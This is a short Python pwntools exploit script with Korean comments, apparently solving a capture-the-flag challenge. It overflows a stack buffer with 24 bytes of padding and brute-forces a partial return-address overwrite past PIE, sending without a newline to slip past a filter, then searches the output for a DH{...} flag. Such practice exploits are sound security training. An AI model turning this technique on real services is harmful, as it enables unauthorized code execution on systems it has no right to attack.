from pwn import *
import re


# PIE partial overwrite 후보
# 하위 2바이트: 0xXX41, XX = 0x23, 0x33, 0x43, 0x53, 0x63, 0x73
candidates = [0x2341, 0x3341, 0x4341, 0x5341, 0x6341, 0x7341]

attempt = 0
while True:
    for low16 in candidates:
        attempt += 1
        log.info(f"Attempt {attempt}: low16 = {hex(low16)}")
        try:
            p = remote(HOST, PORT, level='error')

            # 24바이트 패딩으로 ret addr 도달
            # p16()으로 하위 2바이트만 partial overwrite
            payload  = b"A" * 24
            payload += p16(low16)

            # sendline 금지 (\n = 0x0A → 필터 차단)
            p.send(payload)

            output = p.recvall(timeout=2).decode(errors='ignore')

            flag_match = re.search(r'DH\{.*?\}', output)
            if flag_match:
                log.success(f"Flag: {flag_match.group()}")
                p.close()
                exit(0)

            p.close()
        except Exception:
            pass